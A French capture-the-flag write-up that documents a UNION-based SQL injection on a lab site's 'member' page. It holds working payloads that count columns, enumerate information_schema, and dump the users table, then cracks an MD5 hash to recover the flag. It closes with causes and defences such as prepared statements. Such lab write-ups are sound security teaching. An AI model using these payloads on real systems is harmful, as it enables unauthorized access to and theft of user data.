# 10 - SQL Injection (UNION) sur la page `member`

## Description de la faille

La page `member` permet de rechercher un utilisateur à partir de son **id** (paramètre transmis au serveur).  
L’application construit une requête SQL en incluant directement cette valeur **sans validation ni requêtes préparées**.

Résultat : il est possible d’injecter du SQL via le paramètre d’id et d’utiliser une **UNION-based SQL injection** pour :
- déterminer le nombre de colonnes,
- lire le schéma de la base (tables/colonnes),
- exfiltrer le contenu de la table `users`,
- récupérer une valeur menant au flag.

## Étapes de reproduction

### 1) Déterminer le nombre de colonnes (UNION)
On teste une UNION avec des `NULL` et on ajoute des colonnes jusqu’à ce que la requête ne “crash” plus.

Exemple :
- `1 UNION SELECT NULL, NULL`  
Puis on ajoute un `NULL` :  
- `1 UNION SELECT NULL, NULL, NULL`

Ici, la requête “crash” à **3**, ce qui indique que la requête attend **2 colonnes** côté serveur, il faut aligner l’UNION sur 2 colonnes pour que ça fonctionne.

### 2) Lister toutes les tables
```sql
1 UNION SELECT table_name, NULL
FROM information_schema.tables
WHERE table_schema = database()

```
Tables trouvées : `me`, `users`.

### 3) Lister les colonnes de la table `users`
```sql
1 UNION SELECT column_name, NULL
FROM information_schema.columns
WHERE table_name=0x7573657273
```
`0x7573657273` = `users` (hexadécimal).

Colonnes récupérées :
`user_id, first_name, last_name, town, country, planet, Commentaire, countersign`

### 4) Extraire les données de la table `users`
```sql
1 UNION SELECT CONCAT(
  user_id,0x7c,first_name,0x7c,last_name,0x7c,town,0x7c,country,0x7c,planet,0x7c,Commentaire,0x7c,countersign
), NULL
FROM users
```

On observe notamment pour l’id `5` :
```
5|Flag|GetThe|42|42|42|Decrypt this password -> then lower all the char. Sh256 on it and it's good !|5ff9d0165b4f92b14994e5c685cdce28
```

### 5) Suivre l’indication pour obtenir le flag
- `5ff9d0165b4f92b14994e5c685cdce28` est un MD5 → donne : `FortyTwo`
- Conversion en minuscules : `fortytwo`
- Hash SHA256 de `fortytwo` → donne le flag.

## Bonus - Explications détaillé

Une **SQL injection** survient quand une application concatène des entrées utilisateur dans une requête SQL, permettant à un attaquant de modifier la requête exécutée.  
La variante **UNION-based** permet d’ajouter un second `SELECT` et de faire afficher ses résultats dans la page, ce qui facilite l’exfiltration de données.

Pourquoi ça arrive :
- Paramètre `id` utilisé tel quel dans le SQL (pas de typage strict, pas d’échappement correct).
- Absence de **requêtes préparées** et de validation serveur.
- Messages d’erreur ou comportement permettant d’inférer la structure (nombre de colonnes, etc.).

Impact réel possible :
- Lecture/modification/suppression de données (selon les droits SQL).
- Vol d’identifiants, emails, hashes de mots de passe.

Pour s’en protéger :
- Utiliser des **requêtes préparées** (PDO avec bind, mysqli prepared, ORM, etc.).
- Valider et typer strictement les entrées (un id doit être un entier, refuser tout le reste).
- Compte SQL avec droits minimaux (pas de DROP/FILE/etc.).
- Ne pas exposer d’erreurs SQL, et monitorer les patterns d’injection (`UNION`, `information_schema`, etc.).